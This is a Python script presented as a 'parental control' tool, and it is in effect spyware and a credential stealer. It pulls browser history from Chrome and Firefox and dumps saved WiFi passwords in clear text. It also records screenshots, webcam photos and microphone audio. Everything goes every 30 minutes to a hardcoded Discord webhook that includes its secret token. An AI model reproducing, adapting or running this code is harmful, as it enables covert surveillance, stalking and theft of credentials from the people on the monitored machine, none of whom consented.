#!/usr/bin/env python3
import os,sys,time,json,platform,shutil,sqlite3,socket,uuid,re
from datetime import datetime
from pathlib import Path
from urllib.request import Request,urlopen

import psutil

try:
    import mss
    TEM_MSS=True
except:
    TEM_MSS=False
    print("[!] mss nao instalado")

try:
    import cv2
    TEM_CV=True
except:
    TEM_CV=False
    print("[!] opencv nao instalado")

try:
    import sounddevice as sd
    import scipy.io.wavfile as wav
    TEM_AUDIO=True
except:
    TEM_AUDIO=False
    print("[!] audio nao instalado")

WEBHOOK="https://discord.com/api/webhooks/1459892256084594792/UCjUu_FmaK-p8bK5xr9GW4Q-RWgrar7lNhdH-o40aDYYegdf0O3TsnzBajQdUDubsKT9"

SISTEMA=platform.system()
HOME=str(Path.home())
PASTA=os.path.join(HOME,"monitor")
os.makedirs(PASTA,exist_ok=True)
os.makedirs(os.path.join(PASTA,"img"),exist_ok=True)
os.makedirs(os.path.join(PASTA,"audio"),exist_ok=True)

def ts():
    return datetime.now().strftime("%Y%m%d_%H%M%S")

def hora():
    return datetime.now().strftime("%d/%m/%Y %H:%M:%S")

def enviar_embed(titulo,desc,cor=3447003,campos=None):
    try:
        e={"title":titulo,"description":desc[:4000],"color":cor,"footer":{"text":hora()}}
        if campos:
            e["fields"]=[]
            for n,v,i in campos[:25]:
                e["fields"].append({"name":str(n)[:256],"value":str(v)[:1024],"inline":i})
        req=Request(WEBHOOK,data=json.dumps({"embeds":[e]}).encode())
        req.add_header("Content-Type","application/json")
        req.add_header("User-Agent","Mozilla/5.0")
        urlopen(req,timeout=30)
        print("[+] "+titulo)
        return True
    except Exception as x:
        print("[-] Erro: "+str(x))
        return False

def enviar_arquivo(caminho,titulo=""):
    try:
        if not os.path.exists(caminho):
            return False
        with open(caminho,"rb") as f:
            dados=f.read()
        nome=os.path.basename(caminho)
        b="----B"+str(int(time.time()))
        payload={"embeds":[{"title":titulo if titulo else nome,"color":15105570}]}
        body=("--"+b+"\r\n").encode()
        body+=b'Content-Disposition: form-data; name="payload_json"\r\n'
        body+=b"Content-Type: application/json\r\n\r\n"
        body+=json.dumps(payload).encode()+b"\r\n"
        body+=("--"+b+"\r\n").encode()
        body+=('Content-Disposition: form-data; name="file"; filename="'+nome+'"\r\n').encode()
        body+=b"Content-Type: application/octet-stream\r\n\r\n"
        body+=dados+b"\r\n"
        body+=("--"+b+"--\r\n").encode()
        req=Request(WEBHOOK,data=body)
        req.add_header("Content-Type","multipart/form-data; boundary="+b)
        req.add_header("User-Agent","Mozilla/5.0")
        urlopen(req,timeout=120)
        print("[+] Arquivo: "+nome)
        return True
    except Exception as x:
        print("[-] Erro arquivo: "+str(x))
        return False

def get_loc():
    try:
        req=Request("http://ip-api.com/json/")
        req.add_header("User-Agent","Mozilla/5.0")
        r=urlopen(req,timeout=10)
        d=json.loads(r.read().decode())
        return {"ip":d.get("query","?"),"cidade":d.get("city","?"),"pais":d.get("country","?"),"isp":d.get("isp","?"),"lat":str(d.get("lat","?")),"lon":str(d.get("lon","?"))}
    except:
        return {}

def get_sys():
    try:
        mem=psutil.virtual_memory()
        disco=psutil.disk_usage("C:\\" if SISTEMA=="Windows" else "/")
        bat=psutil.sensors_battery()
        boot=datetime.fromtimestamp(psutil.boot_time())
        return {"so":SISTEMA+" "+platform.release(),"host":platform.node(),"user":os.environ.get("USER",os.environ.get("USERNAME","?")),"cpu":str(psutil.cpu_percent())+"%","ram":str(mem.percent)+"%","disco":str(disco.percent)+"%","bat":str(bat.percent)+"%" if bat else "N/A","uptime":str(datetime.now()-boot).split(".")[0]}
    except:
        return {}

def get_procs():
    try:
        lista=[]
        for p in psutil.process_iter(["name","memory_percent"]):
            try:
                m=p.info.get("memory_percent",0) or 0
                if m>0.1:
                    lista.append({"nome":p.info["name"][:25],"ram":round(m,1)})
            except:
                pass
        lista.sort(key=lambda x:x["ram"],reverse=True)
        return lista[:30]
    except:
        return []

def get_chrome():
    h=[]
    try:
        if SISTEMA=="Windows":
            p=os.path.join(HOME,"AppData","Local","Google","Chrome","User Data","Default","History")
        else:
            p=os.path.join(HOME,".config","google-chrome","Default","History")
        if os.path.exists(p):
            t=os.path.join(PASTA,"ch"+str(int(time.time()))+".db")
            shutil.copy2(p,t)
            c=sqlite3.connect(t)
            for url,titulo,data in c.execute("SELECT url,title,datetime(last_visit_time/1000000-11644473600,'unixepoch','localtime') FROM urls ORDER BY last_visit_time DESC LIMIT 100"):
                h.append({"t":(titulo or "?")[:40],"u":url[:70],"d":str(data)})
            c.close()
            os.remove(t)
    except:
        pass
    return h

def get_firefox():
    h=[]
    try:
        if SISTEMA=="Windows":
            base=os.path.join(HOME,"AppData","Roaming","Mozilla","Firefox","Profiles")
        else:
            base=os.path.join(HOME,".mozilla","firefox")
        if os.path.exists(base):
            for pasta in os.listdir(base):
                places=os.path.join(base,pasta,"places.sqlite")
                if os.path.exists(places):
                    t=os.path.join(PASTA,"ff"+str(int(time.time()))+".db")
                    shutil.copy2(places,t)
                    c=sqlite3.connect(t)
                    for url,titulo,data in c.execute("SELECT url,title,datetime(last_visit_date/1000000,'unixepoch','localtime') FROM moz_places WHERE last_visit_date IS NOT NULL ORDER BY last_visit_date DESC LIMIT 100"):
                        h.append({"t":(titulo or "?")[:40],"u":url[:70],"d":str(data)})
                    c.close()
                    os.remove(t)
                    break
    except:
        pass
    return h

def get_wifi():
    redes=[]
    try:
        if SISTEMA=="Windows":
            o=os.popen("netsh wlan show profiles 2>nul").read()
            for l in o.split("\n"):
                if "Perfil de Todos" in l or "All User Profile" in l:
                    partes=l.split(":")
                    if len(partes)>1:
                        r=partes[1].strip()
                        if r:
                            redes.append(r)
    except:
        pass
    return redes

def get_wifi_pass():
    senhas=[]
    try:
        if SISTEMA=="Windows":
            redes=get_wifi()
            for rede in redes[:20]:
                try:
                    o=os.popen('netsh wlan show profile "'+rede+'" key=clear 2>nul').read()
                    senha="Nao encontrada"
                    for l in o.split("\n"):
                        if "Conte" in l and "Chave" in l or "Key Content" in l:
                            partes=l.split(":")
                            if len(partes)>1:
                                senha=partes[1].strip()
                    senhas.append({"rede":rede,"senha":senha})
                except:
                    pass
    except:
        pass
    return senhas

def get_usb():
    devs=[]
    try:
        if SISTEMA=="Windows":
            o=os.popen("wmic path Win32_USBHub get Name 2>nul").read()
            for l in o.split("\n")[1:]:
                l=l.strip()
                if l:
                    devs.append(l[:50])
        else:
            o=os.popen("lsusb 2>/dev/null").read()
            for l in o.split("\n"):
                if l.strip():
                    devs.append(l.strip()[:50])
    except:
        pass
    return devs[:15]

def get_net():
    info={}
    try:
        info["host"]=socket.gethostname()
        info["mac"]=":".join(re.findall("..","%012x"%uuid.getnode()))
        s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
        s.connect(("8.8.8.8",80))
        info["ip_local"]=s.getsockname()[0]
        s.close()
    except:
        pass
    return info

def screenshot():
    if not TEM_MSS:
        print("[-] Screenshot: mss nao instalado")
        return None
    try:
        arq=os.path.join(PASTA,"img","tela_"+ts()+".png")
        with mss.mss() as sct:
            sct.shot(output=arq)
        if os.path.exists(arq) and os.path.getsize(arq)>1000:
            print("[+] Screenshot OK")
            return arq
    except Exception as x:
        print("[-] Screenshot: "+str(x))
    return None

def camera():
    if not TEM_CV:
        print("[-] Camera: opencv nao instalado")
        return None
    try:
        arq=os.path.join(PASTA,"img","cam_"+ts()+".jpg")
        print("[*] Abrindo camera...")
        cap=None
        for i in range(3):
            if SISTEMA=="Windows":
                cap=cv2.VideoCapture(i,cv2.CAP_DSHOW)
            else:
                cap=cv2.VideoCapture(i)
            if cap and cap.isOpened():
                print("[+] Camera encontrada: "+str(i))
                break
            if cap:
                cap.release()
            cap=None
        if not cap or not cap.isOpened():
            print("[-] Nenhuma camera encontrada")
            return None
        time.sleep(2)
        ret,frame=None,None
        for _ in range(10):
            ret,frame=cap.read()
        cap.release()
        if ret and frame is not None:
            cv2.putText(frame,hora(),(10,30),cv2.FONT_HERSHEY_SIMPLEX,0.7,(0,255,0),2)
            cv2.imwrite(arq,frame)
            print("[+] Camera OK")
            return arq
    except Exception as x:
        print("[-] Camera: "+str(x))
    return None

def gravar_audio(seg=15):
    if not TEM_AUDIO:
        print("[-] Audio: dependencias nao instaladas")
        return None
    try:
        arq=os.path.join(PASTA,"audio","mic_"+ts()+".wav")
        print("[*] Gravando "+str(seg)+"s de audio...")
        rec=sd.rec(int(seg*44100),samplerate=44100,channels=1,dtype="int16")
        sd.wait()
        wav.write(arq,44100,rec)
        print("[+] Audio OK")
        return arq
    except Exception as x:
        print("[-] Audio: "+str(x))
    return None

def executar():
    print("\n"+"="*50)
    print("  MONITORAMENTO - "+hora())
    print("="*50+"\n")
    
    print("[1/10] Localizacao...")
    loc=get_loc()
    
    print("[2/10] Sistema...")
    sys_info=get_sys()
    
    print("[3/10] Processos...")
    procs=get_procs()
    
    print("[4/10] Chrome...")
    chrome=get_chrome()
    
    print("[5/10] Firefox...")
    firefox=get_firefox()
    
    print("[6/10] WiFi + Senhas...")
    wifi_pass=get_wifi_pass()
    
    print("[7/10] USB...")
    usb=get_usb()
    
    print("[8/10] Rede...")
    net=get_net()
    
    print("[9/10] Screenshot...")
    tela=screenshot()
    
    print("[10/10] Camera...")
    cam=camera()
    
    print("\n[*] Gravando audio 15s...")
    aud=gravar_audio(15)
    
    print("\n[*] Enviando para Discord...\n")
    
    campos=[("IP",loc.get("ip","?"),True),("Cidade",loc.get("cidade","?"),True),("Pais",loc.get("pais","?"),True),("ISP",loc.get("isp","?"),True),("Coords",loc.get("lat","?")+", "+loc.get("lon","?"),True)]
    enviar_embed("LOCALIZACAO","Geolocalizacao por IP",3066993,campos)
    time.sleep(1)
    
    campos=[("PC",sys_info.get("host","?"),True),("User",sys_info.get("user","?"),True),("SO",sys_info.get("so","?"),True),("CPU",sys_info.get("cpu","?"),True),("RAM",sys_info.get("ram","?"),True),("Disco",sys_info.get("disco","?"),True),("Bateria",sys_info.get("bat","?"),True),("Uptime",sys_info.get("uptime","?"),True)]
    enviar_embed("SISTEMA","Info do computador",15105570,campos)
    time.sleep(1)
    
    campos=[("Hostname",net.get("host","?"),True),("IP Local",net.get("ip_local","?"),True),("MAC",net.get("mac","?"),True)]
    enviar_embed("REDE","Informacoes de rede",3447003,campos)
    time.sleep(1)
    
    campos=[("Processos",str(len(procs)),True),("Chrome",str(len(chrome)),True),("Firefox",str(len(firefox)),True),("WiFi",str(len(wifi_pass)),True),("USB",str(len(usb)),True)]
    enviar_embed("RESUMO","Totais encontrados",9807270,campos)
    time.sleep(1)
    
    if procs:
        txt=""
        for p in procs[:10]:
            txt+=p["nome"][:20].ljust(22)+"RAM: "+str(p["ram"])+"%\n"
        enviar_embed("TOP 10 PROCESSOS","```\n"+txt+"```",15844367)
        time.sleep(1)
    
    if wifi_pass:
        txt=""
        for w in wifi_pass[:15]:
            txt+=w["rede"][:25]+" : "+w["senha"]+"\n"
        enviar_embed("WIFI + SENHAS","```\n"+txt+"```",15158332)
        time.sleep(1)
    
    if usb:
        txt="\n".join(usb[:10])
        enviar_embed("DISPOSITIVOS USB","```\n"+txt+"```",9936031)
        time.sleep(1)
    
    if cam:
        enviar_arquivo(cam,"FOTO DA WEBCAM")
        time.sleep(1)
    
    if tela:
        enviar_arquivo(tela,"SCREENSHOT")
        time.sleep(1)
    
    if aud:
        enviar_arquivo(aud,"AUDIO 15 SEGUNDOS")
        time.sleep(1)
    
    if chrome:
        txt=""
        for h in chrome[:20]:
            txt+=h["d"][:16]+" | "+h["t"]+"\n"
        enviar_embed("HISTORICO CHROME (20 ultimos)","```\n"+txt+"```",16776960)
        time.sleep(1)
    
    print("\n"+"="*50)
    print("  CONCLUIDO!")
    print("="*50+"\n")

if __name__=="__main__":
    print("\n"+"="*50)
    print("       CONTROLE PARENTAL")
    print("="*50)
    print("\n  Sistema: "+SISTEMA)
    print("  Pasta: "+PASTA)
    print("  Webhook: Configurado")
    print("\n"+"="*50+"\n")
    
    executar()
    
    print("[*] Proxima execucao em 30 minutos...")
    print("[*] Ctrl+C para parar\n")
    
    try:
        while True:
            time.sleep(1800)
            executar()
    except KeyboardInterrupt:
        print("\n[*] Parado pelo utilizador.")
